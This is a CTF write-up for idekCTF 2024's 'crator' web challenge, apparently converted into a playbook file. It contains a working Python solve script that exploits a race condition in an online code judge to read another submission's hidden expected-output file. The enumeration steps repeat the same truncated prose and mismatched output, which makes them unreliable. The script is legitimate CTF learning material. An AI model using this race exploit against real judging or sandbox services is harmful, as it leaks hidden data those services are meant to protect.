---
id: challenge-crator-f18a6d
name: crator
description: Solved by: @siunam 63 solves / 257 points Author: @\_\_jw Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: web
triggers: [crator, general, idekctf 2024]
tools: [burpsuite, python, file]
artifacts: [.gz, .tar, .sqlite]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-0a204eb51d49
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# crator

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-0a204eb51d49.json` (`TECH-4345B10CD28BC5B0`)
**Source validation:** `imported`

## When to use

- crator
- general
- IdekCTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can see that there are 2 problems we can solve. Let's click on the problem "Hello, World!": In this problem, we'll need to print out the string "Hello, World!". Let's click on the "Submit" button: Oh, we need to be authenticated first. Let's create a new account and login then! Then head back to the first problem: Hmm... We can only use Python programming language: Anyway, let's try to print out the string "Hello, World!": Burp Suite HTTP history: Upon submission, it'll s

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.19|20:48:53(HKT)]
└> file crator.tar.gz
crator.tar.gz: gzip compressed data, was "crator.tar", max compression, original size modulo 2^32 81920
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.19|20:48:55(HKT)]
└> tar xvzf crator.tar.gz
attachments/
attachments/Dockerfile
attachments/app/
attachments/app/app.py
attachments/app/db.py
attachments/app/db.sqlite
attachments/app/sandbox.py
attachments/app/templates/
attachments/app/templates/index.html
attachments/app/templates/layout.html
attachments/app/templates/login.html
attachments/app/templates/problem.html
attachments/app/templates/register.html
attachments/app/templates/submission.html
attachments/app/templates/submissions.html
attachments/app/templates/submit.html
```

**Expected:** from sqlalchemy.orm import Session, DeclarativeBase, relationship, Mapped import os from sqlalchemy import create_engine, Column, Integer, String, ForeignKey, select [...] class ProblemTestCase(Base): __tablename__ = 'problem_test_cases' id: int = Column(Integer, primary_key=True) problem_id: str = Column(String, ForeignKey('problems.id')) input: str = Column(String) output: str = Column(String) hidden: bool = Column(Integer) [...] engine = create_engine('sqlite:///db.sqlite') Base.metadata.crea

### 2. Enumeration (command 2)

Index page: In here, we can see that there are 2 problems we can solve. Let's click on the problem "Hello, World!": In this problem, we'll need to print out the string "Hello, World!". Let's click on the "Submit" button: Oh, we need to be authenticated first. Let's create a new account and login then! Then head back to the first problem: Hmm... We can only use Python programming language: Anyway, let's try to print out the string "Hello, World!": Burp Suite HTTP history: Upon submission, it'll s

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.19|21:11:14(HKT)]
└> sqlitebrowser attachments/app/db.sqlite
```

**Expected:** from sqlalchemy.orm import Session, DeclarativeBase, relationship, Mapped import os from sqlalchemy import create_engine, Column, Integer, String, ForeignKey, select [...] class ProblemTestCase(Base): __tablename__ = 'problem_test_cases' id: int = Column(Integer, primary_key=True) problem_id: str = Column(String, ForeignKey('problems.id')) input: str = Column(String) output: str = Column(String) hidden: bool = Column(Integer) [...] engine = create_engine('sqlite:///db.sqlite') Base.metadata.crea

### 3. Exploitation

Armed with the above information, we can write a solve script that contains the following steps: 1. Register a new account 2. Login to that new account 3. Submit 2 problem "Hello, Input!" code at the same time: 1. Submit a correct answer, which temporarily writes the last test case's output to /tmp/1.expected 2. Submit an incorrect answer, which reads the first request's last test case's output at /tmp/1.expected solve.py Flag: <REDACTED_FLAG>

```python
import asyncio
import aiohttp
from bs4 import BeautifulSoup

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.REGISTER_ACCOUNT_URL = f'{self.baseUrl}/register'
        self.USERNAME, self.PASSWORD = 'user', 'password'
        self.LOGIN_URL = f'{self.baseUrl}/login'
        self.SUBMIT_HELLO_INPUT_PROBLEM_URL = f'{self.baseUrl}/submit/helloinput'
        
    async def registerAndLogin(self, session):
        await session.post(self.REGISTER_ACCOUNT_URL, data={ 'username': self.USERNAME, 'password': self.PASSWORD })
        await session.post(self.LOGIN_URL, data={ 'username': self.USERNAME, 'password': self.PASSWORD })
    
    async def sendSubmitRequest(self, session, payload, delay=False):
        # wait for the last test case's output is being written to /tmp/.expected
        if delay == True:
            await asyncio.sleep(0.2)

        async with session.post(self.SUBMIT_HELLO_INPUT_PROBLEM_URL, data={ 'code': payload }, allow_redirects=True) as response:
            responseText = await response.text()
            soup = BeautifulSoup(responseText, 'html.parser')
            result = soup.findAll('pre')[2].text.strip()
            if len(result) == 0:
                return 'No result'

            return result

    async def getAndExecuteSubmitRequestTask(self, session, submissionId):
        correctAnswer = '''\
answer = input()
print(answer)

# we want to print out the correct answer first, 
# then increase the race window
if answer != 'Welcome to Crator':
    while True:
        pass
'''
        payload = f'''\
with open('/tmp/{submissionId}.expected', 'r') as file:
    print(file.read())
'''

        tasks = list()
        tasks.append(self.sendSubmitRequest(session, correctAnswer))
        tasks.append(self.sendSubmitRequest(session, payload, delay=True))
        return await asyncio.gather(*tasks)

    async def solve(self, submissionId='1'):
        async with aiohttp.ClientSession() as session:
            await self.registerAndLogin(session)

            results = await self.getAndExecuteSubmitRequestTask(session, submissionId)
            for i, result in enumerate(results):
                if i == 0:
                    print(f'[+] First request output: {result}')
                elif i == 1:
                    print(f'[+] Second request output: {result}')

if __name__ == '__main__':
    baseUrl = 'https://crator-5ec1b9acda7c9be6.instancer.idek.team/'
    # baseUrl = 'http://localhost:1337'
    solver = Solver(baseUrl)

    # submissionId = '3'
    # asyncio.run(solver.solve(submissionId))
    asyncio.run(solver.solve())
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.20|9:35:47(HKT)] └> python3 solve.py [+] First request output: Welcome to Crator [+] Second request output: <REDACTED_FLAG>

## Placeholders to review

`HKT`, `REGISTER_ACCOUNT_URL`, `USERNAME`, `PASSWORD`, `LOGIN_URL`, `SUBMIT_HELLO_INPUT_PROBLEM_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
